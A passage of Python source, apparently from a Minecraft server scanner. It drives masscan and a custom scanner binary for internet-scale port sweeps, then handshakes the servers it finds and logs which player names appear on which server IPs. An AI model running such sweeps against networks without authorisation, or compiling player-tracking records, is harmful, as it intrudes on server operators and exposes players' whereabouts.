            if ":" in token:
                host, port_txt = token.rsplit(":", 1)
                host = host.strip()
                try:
                    explicit_port = int(port_txt.strip())
                except ValueError:
                    continue
                if not (1 <= explicit_port <= 65535):
                    continue
            else:
                host = token
            try:
                ipaddress.ip_address(host)
                ip_str = host
            except ValueError:
                try:
                    ip_str = socket.gethostbyname(host)
                except Exception:
                    continue
            if explicit_port is None or explicit_port in port_set:
                if expanded_total >= max_hosts:
                    warnings.append("host limit reached; remaining targets skipped")
                    continue
                if is_excluded_ip(ip_str):
                    excluded_hosts += 1
                    continue
                if ip_str not in seen_main:
                    seen_main.add(ip_str)
                    main_ips.append(ip_str)
                    expanded_total += 1
            else:
                if is_excluded_ip(ip_str):
                    excluded_hosts += 1
                    continue
                bucket = foreign.setdefault(explicit_port, [])
                if ip_str not in bucket:
                    bucket.append(ip_str)
                    expanded_total += 1
        except Exception:
            continue

    if excluded_hosts > 0:
        try:
            entries = int(_load_exclude_state().get("entries", 0) or 0)
        except Exception:
            entries = 0
        warnings.insert(0, f"exclude.conf: ~{excluded_hosts:,} host(s) skipped"
                           f" ({entries} entr{'y' if entries == 1 else 'ies'})")

    def estimate(targets, nports):
        hosts = 0
        for spec in targets:
            hosts += _masscan_count_hosts(spec, cap=None)
        return hosts * max(1, nports)

    runs = []
    if ranges or main_ips:
        tgts = list(ranges) + list(main_ips)
        runs.append({"targets": tgts, "ports": list(ports),
                     "estimate": estimate(tgts, len(ports))})
    for p in sorted(foreign):
        tgts = list(foreign[p])
        runs.append({"targets": tgts, "ports": [p],
                     "estimate": estimate(tgts, 1)})
    return runs, warnings


def minescan_estimate_seconds(runs, rate):
    """Expected sweep duration in seconds (probes/rate), estimate-only."""
    try:
        rate = max(1, int(rate))
    except Exception:
        rate = MASSCAN_DEFAULT_RATE
    try:
        probes = sum(int(r.get("estimate", 0) or 0) for r in (runs or []))
    except Exception:
        probes = 0
    return probes / rate


def minescan_default_timeout(runs, rate):
    """Watchdog timeout scaled to the sweep size: expected + margin."""
    try:
        expected = minescan_estimate_seconds(runs, rate)
    except Exception:
        expected = 0
    return max(180, int(expected + MINESCAN_OUTPUT_TIMEOUT_MARGIN + 60))


def format_minescan_status(stats, found, total=None):
    """Status-bar text for a live minescan sweep."""
    try:
        att = int((stats or {}).get("attempts", 0) or 0)
    except Exception:
        att = 0
    try:
        total_n = int(total or 0)
    except Exception:
        total_n = 0
    if total_n > 0:
        parts = [f"minescan: {att:,}/{total_n:,} attempts",
                 f"{(stats or {}).get('tcp_open', 0)} open",
                 f"Minecraft: {found}"]
    else:
        parts = [f"minescan: {att:,} attempts",
                 f"{(stats or {}).get('tcp_open', 0)} open",
                 f"Minecraft: {found}"]
    try:
        rate = float((stats or {}).get("rate", 0) or 0)
        if rate > 0:
            parts.append(f"{rate:.0f}/s")
    except Exception:
        pass
    return " | ".join(parts)


def run_minescan_streaming(targets, ports, rate=0, concurrency=MINESCAN_CONCURRENCY,
                           retries=MINESCAN_RETRIES,
                           connect_timeout=MINESCAN_CONNECT_TIMEOUT,
                           minecraft_timeout=MINESCAN_MINECRAFT_TIMEOUT,
                           protocol_version=PROTOCOL_VERSION, timeout=None,
                           exe=None, on_hit=None, on_stats=None,
                           stop_event=None):
    """Run webscan on one target list, calling on_hit(dict) live per hit.

    Targets are written to a temp file (one IP/CIDR per line) so huge
    ranges never hit command-line limits. Returns (hits, note). Raises
    FileNotFoundError when the binary is missing, ScanStopped on cancel,
    TimeoutError on timeout, RuntimeError on hard failure with no hits.
    Thread-safe callbacks: reader threads, portable (no select-on-pipes,
    which Windows lacks).
    """
    exe = exe or locate_minescan_binary()
    if not exe:
        raise FileNotFoundError(
            "webscan binary not found. Build it with `cargo build --release` from "
            "the webscan source (binary: target/release/webscan) or set WEBSCAN_BIN.")
    ports = list(dict.fromkeys(int(p) for p in (ports or [25565]) if 1 <= int(p) <= 65535)) or [25565]
    targets = [t for t in (targets or []) if t]
    if not targets:
        return [], "no targets"
    if timeout is None:
        timeout = 0
    try:
        rate = max(0, int(rate))
    except Exception:
        rate = 0

    fd, targets_path = tempfile.mkstemp(prefix="minescan_targets_", suffix=".txt",
                                        text=True)
    try:
        with os.fdopen(fd, "w", encoding="utf-8") as f:
            for spec in dict.fromkeys(targets):
                f.write(f"{spec}\n")
    except Exception:
        try:
            os.unlink(targets_path)
        except Exception:
            pass
        raise

    cmd = [exe, targets_path, "-p", ",".join(str(p) for p in ports),
           "--output", "ndjson",
           "--concurrency", str(max(1, min(int(concurrency), 100000))),
           "--rate", str(rate),
           "--retries", str(max(0, min(int(retries), 10))),
           "--connect-timeout", str(max(1, min(int(connect_timeout), 120))),
           "--minecraft-timeout", str(max(1, min(int(minecraft_timeout), 120))),
           "--protocol-version", str(int(protocol_version))]
    try:
        proc = subprocess.Popen(cmd, stdout=subprocess.PIPE, stderr=subprocess.PIPE,
                                stdin=subprocess.DEVNULL)
    except FileNotFoundError:
        try:
            os.unlink(targets_path)
        except Exception:
            pass
        raise FileNotFoundError("webscan binary not found. Install it or use another backend.")

    hits = []
    hits_lock = threading.Lock()
    err_tail = []
    last_stats = {"attempts": 0, "tcp_open": 0, "minecraft": 0, "rate": 0.0, "elapsed": 0}
    last_stats_at = [0.0]

    def emit_hit(hit):
        with hits_lock:
            hits.append(hit)
        if on_hit:
            try:
                on_hit(hit)
            except Exception:
                pass

    def feed_stats(seg):
        stats = parse_minescan_stats(seg)
        if not stats:
            return
        now = time.time()
        with hits_lock:
            advanced = stats["attempts"] != last_stats["attempts"]
            last_stats.update(stats)
        if on_stats and advanced and (now - last_stats_at[0] >= 0.5):
            last_stats_at[0] = now
            try:
                on_stats(dict(stats))
            except Exception:
                pass

    def read_stdout():
        buf = ""
        try:
            while True:
                chunk = proc.stdout.read1(65536) if hasattr(proc.stdout, "read1") else proc.stdout.read(65536)
                if not chunk:
                    break
                try:
                    buf += chunk.decode("utf-8", errors="replace")
                except Exception:
                    continue
                while "\n" in buf:
                    line, buf = buf.split("\n", 1)
                    hit = parse_minescan_hit(line)
                    if hit is not None:
                        emit_hit(hit)
        except Exception:
            pass
        finally:
            if buf.strip():
                hit = parse_minescan_hit(buf)
                if hit is not None:
                    emit_hit(hit)

    def read_stderr():
        frag = ""
        try:
            while True:
                chunk = proc.stderr.read1(65536) if hasattr(proc.stderr, "read1") else proc.stderr.read(65536)
                if not chunk:
                    break
                try:
                    text = chunk.decode("utf-8", errors="replace")
                except Exception:
                    continue
                for ch in text:
                    if ch == "\r" or ch == "\n":
                        if frag.strip():
                            feed_stats(frag)
                            if len(err_tail) < 20 and parse_minescan_stats(frag) is None:
                                err_tail.append(frag.strip()[:500])
                            frag = ""
                    elif len(frag) < 4096:
                        frag += ch
                if frag.strip():
                    feed_stats(frag)
        except Exception:
            pass

    t_out = threading.Thread(target=read_stdout, daemon=True)
    t_err = threading.Thread(target=read_stderr, daemon=True)
    t_out.start()
    t_err.start()
    start = time.time()
    timed_out = False
    try:
        while True:
            if stop_event is not None and stop_event.is_set():
                try:
                    proc.kill()
                except Exception:
                    pass
                raise ScanStopped("scan stopped by user")
            if timeout and (time.time() - start) > timeout:
                timed_out = True
                try:
                    proc.kill()
                except Exception:
                    pass
                break
            try:
                rc = proc.wait(timeout=0.25)
                if rc is not None:
                    break
            except subprocess.TimeoutExpired:
                pass
    finally:
        t_out.join(timeout=10)
        t_err.join(timeout=10)
        try:
            os.unlink(targets_path)
        except Exception:
            pass
    with hits_lock:
        found = list(hits)
    if stop_event is not None and stop_event.is_set():
        raise ScanStopped("scan stopped by user")
    if timed_out:
        if found:
            return found, f"[partial: timed out after {int(time.time() - start)}s]"
        raise TimeoutError("minescan timed out with no hits")
    try:
        returncode = proc.returncode
    except Exception:
        returncode = -1
    if returncode not in (0, None):
        tail = "\n".join(err_tail[-5:]).strip()[:500]
        if found:
            return found, (tail or f"exit {returncode}")
        raise RuntimeError(f"minescan failed (exit {returncode})" + (f": {tail}" if tail else ""))
    return found, ""


def _drain_masscan_stdout(proc, timeout, frag_cb, progress_cb=None, note_cap=4096,
                           stop_event=None):
    """Feed \\r/\\n-separated stdout fragments to callbacks until EOF.

    masscan's progress line uses bare \\r (no newline), so the pipe is read
    in chunks and split on both characters; result lines use \\n. Progress
    fragments go to progress_cb(pct, rate); other fragments go to
    frag_cb(frag), which returns True when it consumed a result line.
    Unmatched text (capped) is returned for error notes.
    Returns (timed_out, other_text). Kills proc after timeout.
    """
    timed_out = {"hit": False}

    def _kill():
        try:
            if proc.poll() is None:
                timed_out["hit"] = True
                proc.kill()
        except Exception:
            pass

    watchdog = threading.Timer(timeout, _kill)
    watchdog.daemon = True
    other_parts = []
    other_len = 0

    def handle_fragment(frag):
        nonlocal other_len
        frag = (frag or "").strip()
        if not frag:
            return
        # NOTE: no early return after progress — masscan glues the \r status
        # text directly onto the next result line, so one fragment can hold
        # both ("...found=1Discovered open port ...").
        prog_matched = parse_masscan_progress(frag) is not None
        if prog_matched and progress_cb is not None:
            try:
                progress_cb(*parse_masscan_progress(frag))
            except Exception:
                pass
        try:
            matched = frag_cb(frag)
        except Exception:
            matched = False
        if not matched and not prog_matched and other_len < note_cap:
            other_parts.append(frag[:500])
            other_len += len(frag[:500])

    decoder = codecs.getincrementaldecoder("utf-8")(errors="replace")
    buf = ""
    # A stop request must kill masscan even while the stdout read below is
    # blocked (quiet sweep periods); the drain then raises ScanStopped.
    if stop_event is not None and not stop_event.is_set():
        def _watch_stop():
            while proc.poll() is None:
                if stop_event.wait(0.25):
                    try:
                        proc.kill()
                    except Exception:
                        pass
                    return
        try:
            th = threading.Thread(target=_watch_stop, daemon=True)
            th.start()
        except Exception:
            pass
    try:
        watchdog.start()
        while True:
            try:
                chunk = proc.stdout.read1(65536)
            except Exception:
                break
            if not chunk:
                break
            try:
                buf += decoder.decode(chunk)
            except Exception:
                continue
            if "\r" in buf or "\n" in buf:
                parts = re.split(r"[\r\n]+", buf)
                buf = parts.pop()
                for frag in parts:
                    handle_fragment(frag)
        try:
            buf += decoder.decode(b"", final=True)
        except Exception:
            pass
        if buf.strip():
            handle_fragment(buf)
        try:
            proc.wait(timeout=10)
        except subprocess.TimeoutExpired:
            _kill()
            try:
                proc.wait(timeout=10)
            except Exception:
                pass
    finally:
        try:
            watchdog.cancel()
        except Exception:
            pass
        for stream in (getattr(proc, "stdout", None), getattr(proc, "stderr", None)):
            try:
                if stream:
                    stream.close()
            except Exception:
                pass
    if stop_event is not None and stop_event.is_set():
        raise ScanStopped("scan stopped by user")
    return timed_out["hit"], "\n".join(other_parts).strip()[:note_cap]


def _masscan_proc_error_info(proc, output):
    """(returncode, failed_bool) for a finished masscan process."""
    try:
        returncode = proc.returncode
    except Exception:
        returncode = -1
    failed = (returncode not in (0, None)) or _masscan_failure_markers(output)
    return returncode, failed


def run_masscan_open_ports(masscan_targets, ports, rate=MASSCAN_DEFAULT_RATE,
                           wait=MASSCAN_DEFAULT_WAIT, timeout=None, exe=None,
                           use_sudo=False, sudo_password=None):
    """Run masscan SYN discovery. Returns (open_targets, stderr_note).

    open_targets is a list of 'ip:port' strings with TCP open.
    Raises FileNotFoundError when masscan is missing, PermissionError when raw
    sockets are denied (needs root/admin), TimeoutError on timeout.
    Results stream through stdout (`-oJ -`); no temp result files are used
    (only a temp --excludefile when exclude.conf has entries).
    """
    exe = exe or shutil.which("masscan")
    if not exe:
        if MASSCAN_BIN and os.path.isabs(MASSCAN_BIN) and os.path.exists(MASSCAN_BIN):
            exe = MASSCAN_BIN
        else:
            raise FileNotFoundError("masscan binary not found. Install masscan or use Python backend.")
    ports = list(dict.fromkeys(int(p) for p in (ports or [25565]) if 1 <= int(p) <= 65535)) or [25565]
    try:
        rate = max(100, min(int(rate), 1000000))
    except Exception:
        rate = MASSCAN_DEFAULT_RATE
    try:
        wait = max(0, min(int(wait), 60))
    except Exception:
        wait = MASSCAN_DEFAULT_WAIT
    if not masscan_targets:
        return [], "no targets"

    port_spec = _format_port_spec(ports)
    base_cmd = [exe]
    if use_sudo:
        if not sudo_available():
            raise PermissionError(
                "sudo is not available on this system. Run as Administrator/root "
                "or use the Python backend."
            )
        # -S reads the password from stdin, -p "" suppresses sudo's own prompt.
        base_cmd = ["sudo", "-S", "-p", "", exe]
    targets_path = _write_masscan_targets_file(masscan_targets)
    target_args = (["-iL", targets_path] if targets_path
                   else list(masscan_targets))
    exclude_path = _write_masscan_exclude_file()
    exclude_args = ["--excludefile", exclude_path] if exclude_path else []
    cmd = base_cmd + target_args + exclude_args + [
        "-p", port_spec,
        "--open",
        "--rate", str(rate),
        "--wait", str(wait),
        "-oJ", "-",
    ]
    if timeout is None:
        timeout = _masscan_default_timeout(masscan_targets, ports, rate, wait)
    try:
        try:
            proc = _masscan_popen(cmd, sudo_password if use_sudo else None)
        except FileNotFoundError:
            raise FileNotFoundError("masscan binary not found. Install masscan or use Python backend.")
        try:
            stdout, stderr = proc.communicate(timeout=timeout)
        except subprocess.TimeoutExpired:
            try:
                proc.kill()
            except Exception:
                pass
            try:
                stdout, stderr = proc.communicate(timeout=10)
            except Exception:
                stdout, stderr = "", ""
            raise TimeoutError(f"masscan timed out after {timeout}s")
        except TimeoutError:
            raise
        except Exception as exc:
            raise RuntimeError(f"masscan failed to run: {exc}")
    finally:
        _remove_masscan_exclude_file(exclude_path)
        _remove_masscan_targets_file(targets_path)
    output = (stderr or "").strip()
    opened = parse_masscan_json_text(stdout or "")
    returncode, failed = _masscan_proc_error_info(proc, output)
    if failed:
        if opened:
            return opened, output[:500]
        _raise_masscan_error(returncode, output)
    return opened, (output[:500] if output else "")


_MASSCAN_LIST_LINE_RE = re.compile(r"open\s+tcp\s+(\d{1,5})\s+(\S+)")

def parse_masscan_list_line(line):
    """Parse one masscan -oL line ('open tcp 25565 1.2.3.4 ...') into 'ip:port'."""
    m = _MASSCAN_LIST_LINE_RE.search(line or "")
    if not m:
        return None
    try:
        port = int(m.group(1))
    except ValueError:
        return None
    host = m.group(2)
    if not host or not (1 <= port <= 65535):
        return None
    return f"{host}:{port}"


def sudo_available():
    """True when a sudo binary exists (Linux/macOS privilege escalation path)."""
    return os.name != "nt" and shutil.which("sudo") is not None


def sudo_noninteractive_ok(timeout=10):
    """True when sudo works without a password (root, passwordless sudo, cached creds)."""
    if not sudo_available():
        return False
    try:
        proc = subprocess.run(["sudo", "-n", "true"],
                              capture_output=True, text=True, timeout=timeout)
        return proc.returncode == 0
    except Exception:
        return False


def run_masscan_streaming(masscan_targets, ports, rate=MASSCAN_DEFAULT_RATE,
                          wait=MASSCAN_DEFAULT_WAIT, on_open=None, on_scan_progress=None,
                          timeout=None, exe=None, use_sudo=False, sudo_password=None,
                          stop_event=None, shard=None, seed=None):
    """Run masscan and call on_open(ip_port) live as open ports are found.

    masscan runs with `--interactive` (which flushes a `Discovered open
    port ...` line to stdout per hit) plus `-oL -` as a backup stream, so
    callers can handshake/display each host immediately instead of waiting
    for the whole sweep. Everything flows through pipes; no temp files are
    used, so there is nothing a privileged/unprivileged user mismatch can
    fail to open. Returns (found_list, note). Raises FileNotFoundError when
    masscan is missing, PermissionError when raw sockets are denied, and
    TimeoutError on timeout.

    When use_sudo is True, masscan runs under `sudo -S` (password fed via
    stdin when sudo_password is given, otherwise relies on cached/passwordless
    sudo so it can never hang on a tty prompt).
    """
    exe = exe or shutil.which("masscan")
    if not exe:
        if MASSCAN_BIN and os.path.isabs(MASSCAN_BIN) and os.path.exists(MASSCAN_BIN):
            exe = MASSCAN_BIN
        else:
            raise FileNotFoundError("masscan binary not found. Install masscan or use Python backend.")
    ports = list(dict.fromkeys(int(p) for p in (ports or [25565]) if 1 <= int(p) <= 65535)) or [25565]
    try:
        rate = max(100, min(int(rate), 1000000))
    except Exception:
        rate = MASSCAN_DEFAULT_RATE
    try:
        wait = max(0, min(int(wait), 60))
    except Exception:
        wait = MASSCAN_DEFAULT_WAIT
    if not masscan_targets:
        return [], "no targets"

    port_spec = _format_port_spec(ports)
    base_cmd = [exe]
    if use_sudo:
        if not sudo_available():
            raise PermissionError(
                "sudo is not available on this system. Run as Administrator/root "
                "or use the Python backend."
            )
        # -S reads the password from stdin, -p "" suppresses sudo's own prompt.
        base_cmd = ["sudo", "-S", "-p", "", exe]
    targets_path = _write_masscan_targets_file(masscan_targets)
    target_args = (["-iL", targets_path] if targets_path
                   else list(masscan_targets))
    # --interactive prints (and flushes) one 'Discovered open port ...' line
    # per hit; -oL - mirrors the same hits as list lines on the same pipe.
    # --excludefile (when exclusions exist) satisfies masscan's "range too
    # big" confirmation for internet-scale sweeps, and makes masscan itself
    # skip excluded hosts as a second layer under our own range carving.
    exclude_path = _write_masscan_exclude_file()
    exclude_args = ["--excludefile", exclude_path] if exclude_path else []
    shard_args = _masscan_shard_args(shard, seed)
    cmd = base_cmd + target_args + exclude_args + shard_args + [
        "-p", port_spec,
        "--open",
        "--rate", str(rate),
        "--wait", str(wait),
        "--interactive",
        "-oL", "-",
    ]
    if timeout is None:
        timeout = _masscan_default_timeout(masscan_targets, ports, rate, wait)
    found = []
    seen = set()

    def emit(ip_port):
        if (not ip_port or ip_port in seen or is_ignored(ip_port)
                or _target_is_excluded(ip_port)):
            return
        seen.add(ip_port)
        found.append(ip_port)
        if on_open:
            try:
                on_open(ip_port)
            except Exception:
                pass

    def handle_result(frag):
        ip_port = parse_masscan_discovered_line(frag)
        if ip_port is None:
            ip_port = parse_masscan_list_line(frag)
        if ip_port:
            emit(ip_port)
            return True
        return False

    try:
        try:
            proc = _masscan_popen(cmd, sudo_password if use_sudo else None,
                                  merge_stderr=True, binary_stream=True)
        except FileNotFoundError:
            raise FileNotFoundError("masscan binary not found. Install masscan or use Python backend.")
        # One merged pipe: masscan's \r progress, flushed Discovered lines and
        # buffered -oL lines all arrive here; nothing can deadlock or stay hidden.
        timed_out, other = _drain_masscan_stdout(proc, timeout, handle_result,
                                                 progress_cb=on_scan_progress,
                                                 stop_event=stop_event)
        stderr = other
        if timed_out:
            if found:
                note = (stderr[:400] + " " if stderr else "") + f"[partial: timed out after {timeout}s]"
                return found, note.strip()
            raise TimeoutError(f"masscan timed out after {timeout}s")
        returncode, failed = _masscan_proc_error_info(proc, stderr)
        if failed:
            # An old masscan may not know --interactive; retry plainly (batched).
            if "interactive" in (stderr or "") and "unknown" in (stderr or "").lower():
                return _run_masscan_streaming_plain(
                    base_cmd, target_args, port_spec, rate, wait,
                    timeout, found, seen, emit, sudo_password if use_sudo else None,
                    exclude_args=exclude_args, shard_args=shard_args,
                    on_scan_progress=on_scan_progress, stop_event=stop_event)
            if found:
                return found, stderr[:500]
            _raise_masscan_error(returncode, stderr)
        return found, (stderr[:500] if stderr else "")
    finally:
        _remove_masscan_exclude_file(exclude_path)
        _remove_masscan_targets_file(targets_path)


def _run_masscan_streaming_plain(base_cmd, target_args, port_spec, rate, wait,
                                 timeout, found, seen, emit, sudo_password,
                                 exclude_args=None, shard_args=None,
                                 on_scan_progress=None, stop_event=None):
    """Fallback for masscan builds without --interactive: same merged stream
    with only -oL - list lines (still live in chunks, no temp files)."""
    cmd = base_cmd + list(target_args) + list(exclude_args or []) + list(shard_args or []) + [
        "-p", port_spec,
        "--open",
        "--rate", str(rate),
        "--wait", str(wait),
        "-oL", "-",
    ]
    try:
        proc = _masscan_popen(cmd, sudo_password,
                              merge_stderr=True, binary_stream=True)
    except FileNotFoundError:
        raise FileNotFoundError("masscan binary not found. Install masscan or use Python backend.")

    def handle_result(frag):
        ip_port = parse_masscan_list_line(frag)
        if ip_port:
            emit(ip_port)
            return True
        return False

    timed_out, other = _drain_masscan_stdout(proc, timeout, handle_result,
                                             progress_cb=on_scan_progress,
                                             stop_event=stop_event)
    stderr = other
    if timed_out:
        if found:
            note = (stderr[:400] + " " if stderr else "") + f"[partial: timed out after {timeout}s]"
            return found, note.strip()
        raise TimeoutError(f"masscan timed out after {timeout}s")
    returncode, failed = _masscan_proc_error_info(proc, stderr)
    if failed:
        if found:
            return found, stderr[:500]
        _raise_masscan_error(returncode, stderr)
    return found, (stderr[:500] if stderr else "")


class UserLogManager:
    """
    Thread-safe player -> latest server view.

    The database is the source of truth: each ``server_history`` row carries
    its sampled roster blob and ``server_state`` supplies the MOTD.  This
    in-memory cache only keeps the User Log tab responsive.  Legacy
    ``user_log.json`` data is imported into the DB once, then the JSON file
    is retired.
    """
    def __init__(self):
        self._entries = {}
        self._lock = threading.Lock()
        self._load_lock = threading.Lock()
        self._notify_lock = threading.Lock()
        self._tab = None
        self._loaded = False
        self._last_notify = 0.0

    def attach_tab(self, tab: "UserLogTab"):
        self._tab = tab
        tab.bind_manager(self)
        tab.request_refresh(initial=True)

    def _migrate_legacy_json(self):
        """Import an old user_log.json once, so no player data is lost."""
        path = USER_LOG_FILE
        if not os.path.exists(path):
            return
        try:
            with open(path, "r", encoding="utf-8") as f:
                data = json.load(f)
        except Exception:
            return
        if not isinstance(data, list):
            return
        rows = []
        for row in data[:MAX_USER_LOG_ENTRIES]:
            if not isinstance(row, dict):
                continue
            try:
                player = _clean_player_name(row.get("player"))
                if db_format.is_anonymous_player_name(player):
                    continue
                ip_port = strict_ip_port(row.get("ip"))
                seen_at = float(row.get("last_seen") or 0)
            except Exception:
                continue
            if player and ip_port and seen_at > 0:
                rows.append((ip_port, player, seen_at))
        try:
            _ensure_server_db()
            if rows:
                grouped = {}
                for ip_port, player, seen_at in rows:
                    grouped.setdefault((ip_port, seen_at), []).append(player)
                with _SERVER_DB_LOCK:
                    con = _server_db_connect()
                    try:
                        for (ip_port, seen_at), names in grouped.items():
                            db_format.insert_history(
                                con, ip_port, seen_at, None, None, names,
                                synced=0)
                        con.commit()
                    finally:
                        con.close()
            # Retire the old file so it cannot be imported twice.
            try:
                os.replace(path, path + ".migrated")
            except Exception:
                pass
        except Exception:
            pass

    def _load_from_db(self):
        loaded = {}
        try:
            _ensure_server_db()
            import sqlite3
            with _SERVER_DB_LOCK:
                con = _server_db_connect()
                try:
                    con.row_factory = sqlite3.Row
                    # Newest sighting first; the first appearance of a name
                    # is its latest sighting.  Rosters are parsed only until
                    # the User Log cap is reached.
                    cur = con.execute(
                        "SELECT i.ip_port, h.seen_at, h.players"
                        " FROM server_history h"
                        " JOIN server_ids i ON i.server_id=h.server_id"
                        " WHERE h.players IS NOT NULL"
                        " ORDER BY h.seen_at DESC")
                    for row in cur:
                        ip = str(row["ip_port"] or "")
                        seen_at = int(row["seen_at"] or 0)
                        for player in db_format.decode_player_blob(
                                row["players"]):
                            if player in loaded:
                                continue
                            loaded[player] = {
                                "ip": ip,
                                "motd": "",
                                "last_seen": seen_at,
                            }
                            if len(loaded) >= MAX_USER_LOG_ENTRIES:
                                break
                        if len(loaded) >= MAX_USER_LOG_ENTRIES:
                            break
                    motd_by_ip = {}
                    ips = list({entry["ip"] for entry in loaded.values()
                                if entry["ip"]})
                    for start in range(0, len(ips), 500):
                        chunk = ips[start:start + 500]
                        marks = ",".join("?" * len(chunk))
                        for row in con.execute(
                                f"SELECT ip_port, motd FROM server_state"
                                f" WHERE ip_port IN ({marks})", chunk):
                            motd_by_ip[str(row["ip_port"] or "")] = str(
                                row["motd"] or "")
                    for entry in loaded.values():
                        entry["motd"] = motd_by_ip.get(entry["ip"], "")
                finally:
                    con.close()
        except Exception:
            loaded = {}
        with self._lock:
            # Keep anything observed in memory since the query started.
            loaded.update(self._entries)
            self._entries = loaded

    def _ensure_loaded(self):
        if self._loaded:
            return
        with self._load_lock:
            if self._loaded:
                return
            self._migrate_legacy_json()
            self._load_from_db()
            self._loaded = True

    def snapshot(self):
        self._ensure_loaded()
        with self._lock:
            return [
                {
                    "player": player,
                    "ip": data["ip"],
                    "motd": data["motd"],
                    "last_seen": data["last_seen"]
                }
                for player, data in self._entries.items()
            ]

    def update_from_result(self, result: dict):
        sample = result.get("players_sample") or []
        if not sample:
            return
        ip = result.get("ip", "")
        motd = sanitize_motd(result.get("motd", ""))[:MAX_MOTD_CHARS]
        now = time.time()
        changed = False
        with self._lock:
            for _pid, pname in sample:
                player = _clean_player_name(pname)
                if not player or db_format.is_anonymous_player_name(player):
                    continue
                # A hostile server can keep inventing sample names; cap the
                # on-disk player log so it cannot grow without bound.
                if (player not in self._entries
                        and len(self._entries) >= MAX_USER_LOG_ENTRIES):
                    break
                entry = self._entries.get(player)
                if not entry or entry["ip"] != ip or entry["motd"] != motd:
                    self._entries[player] = {"ip": ip, "motd": motd, "last_seen": now}
                else:
                    self._entries[player]["last_seen"] = now
                changed = True
        if changed:
            self._notify_due()

    def _notify_due(self):
        """Coalesce tab refreshes during high-rate rescans."""
        now = time.time()
        with self._notify_lock:
            if now - self._last_notify < USER_LOG_REFRESH_INTERVAL:
                return
            self._last_notify = now
        self._notify_tab()

    def flush(self):
        """Force the tab to pick up the latest cached entries."""
        self._last_notify = 0.0
        self._notify_due()

    def _notify_tab(self):
        if self._tab:
            self._tab.request_refresh()


USER_LOG_MANAGER = UserLogManager()

def fetch_server_favicon_bytes(entry):  # returns raw PNG bytes or None
    try:
        host, port = split_host_port(entry)
        with socket.create_connection((host, port), timeout=ICON_FETCH_TIMEOUT) as sock:
            sock.settimeout(ICON_FETCH_TIMEOUT)
            handshake = (
                varint_encode(0x00) +
                varint_encode(PROTOCOL_VERSION) +
                write_string(host) +
                struct.pack('>H', port) +
                varint_encode(1)
            )
            sock.sendall(varint_encode(len(handshake)) + handshake +
                         varint_encode(1) + b'\x00')
            data = recv_status_json(
                sock, MAX_FAVICON_RESPONSE_BYTES).decode('utf-8')
            response = json.loads(data)
            fav = response.get('favicon')
            if isinstance(fav, str) and fav.startswith('data:image/'):
                header, sep, payload = fav.partition(',')
                if not sep or ';base64' not in header.lower():
                    return None
                mime = header.split(':', 1)[1].split(';', 1)[0].strip().lower()
                # Minecraft favicons are PNG (some servers use JPEG). Do not
                # hand SVG/GIF/other codecs to the image loader just because a
                # hostile server labels its payload that way.
                if mime not in ('image/png', 'image/jpeg', 'image/jpg'):
                    return None
                return base64.b64decode(payload)
    except Exception:
        pass
    return None

# GUI-friendly scan with streaming callbacks
def scan_servers_gui(servers, on_start=None, on_result=None, on_progress=None, login_probe=False,
                     stop_event=None, record_failures=False,
                     record_results=True, user_log=True,
                     workers=None, offline_counts=None, failed_targets=None,
                     timeout=None):
    filtered = [s for s in servers if not is_ignored(s)]
    results, online_lines = [], []
    total, done = len(filtered), 0

    def task(ip):
        if _SHUTDOWN.is_set():
            return None
        if on_start:
            try: on_start(ip)
            except Exception: pass
        # The batch loop below persists results with one transaction.
        return ping_server(ip, persist=False, timeout=timeout)

    # More in-flight handshakes, but DB/user-log writes are batched so the
    # workers spend their time on the network instead of fsync per server.
    if workers is None:
        workers = STATUS_WORKERS
    try:
        workers = int(workers)
    except Exception:
        workers = STATUS_WORKERS
    workers = min(max(1, workers), max(1, total))
    executor = ThreadPoolExecutor(max_workers=workers)
    # Keep a bounded number of futures in flight instead of materializing one
    # Future per target: huge direct rescan batches (hundreds of thousands of
    # endpoints) would otherwise hold all their futures in memory before the
    # first handshake even starts.
    max_in_flight = max(workers * 2, 1)
    pending = set()
    target_of = {}
    next_index = 0
    stopped = False

    def submit_more():
        nonlocal next_index
        while (not stopped and len(pending) < max_in_flight
               and next_index < len(filtered)
               and not _SHUTDOWN.is_set()
               and not (stop_event is not None and stop_event.is_set())):
            target = filtered[next_index]
            next_index += 1
            fut = executor.submit(task, target)
            pending.add(fut)
            target_of[fut] = target

    try:
        submit_more()
        while pending:
            if _SHUTDOWN.is_set() or (
                    stop_event is not None and stop_event.is_set()):
                stopped = True
                break
            # Short wait (instead of as_completed) so a stop request is
            # honored promptly even while every worker is mid-handshake.
            done_set, pending = wait(pending, timeout=0.25,
                                     return_when=FIRST_COMPLETED)
            fetched = []
            failed = []
            for fut in done_set:
                target = target_of.pop(fut, None)
                r = fut.result()
                done += 1
                fetched.append(r)
                if r is None and (record_failures
                                  or failed_targets is not None):
                    if target is not None:
                        failed.append(target)
            completed = [r for r in fetched if r]
            if completed and record_results:
                try:
                    record_server_results(completed, source="scan")
                except Exception:
                    pass
            if failed:
                if failed_targets is not None:
                    failed_targets.extend(failed)
                else:
                    try:
                        marked = record_server_failures(failed)
                        if marked and offline_counts is not None:
                            offline_counts.append(marked)
                    except Exception:
                        pass

            progress_done = done - len(fetched)
            for r in fetched:
                progress_done += 1
                if r and not r.get("duplicate"):
                    results.append(r)
                    line = format_result_line(
                        r['ip'], r['motd'], r['players'],
                        r['max_players'], r['version'])
                    if r['players'] > 0:
                        online_lines.append(line)
                    if user_log:
                        USER_LOG_MANAGER.update_from_result(r)
                    if on_result:
                        try: on_result(r, line)
                        except Exception: pass

                if on_progress:
                    try: on_progress(progress_done, total)
                    except Exception: pass
            submit_more()
    except BaseException:
        # Ctrl+C / SIGTERM / any hard error: never wait for the queue.
        stopped = True
        raise
    finally:
        if user_log:
            USER_LOG_MANAGER.flush()
        if stopped:
            for f in pending:
                try: f.cancel()
                except Exception: pass
            target_of.clear()
            executor.shutdown(wait=False, cancel_futures=True)
        else:
            executor.shutdown(wait=True)

    return results, online_lines

# ==================== Server Monitor State ====================

def load_server_monitor_state():
    if not os.path.exists(SERVER_MONITOR_FILE):
        return {"servers": {}}
    try:
        with open(SERVER_MONITOR_FILE, "r", encoding="utf-8") as f:
            data = json.load(f)
    except Exception:
        return {"servers": {}}
    if not isinstance(data, dict):
        return {"servers": {}}
    data.setdefault("servers", {})
    return data

def save_server_monitor_state(state):
    try:
        with open(SERVER_MONITOR_FILE, "w", encoding="utf-8") as f:
            json.dump(state, f, indent=2)
    except Exception:
        pass

def _ensure_monitor_server_entry(state, ip):
    if "servers" not in state:
        state["servers"] = {}
    entries = state["servers"]
    if ip not in entries:
        entries[ip] = {
            "ip": ip,
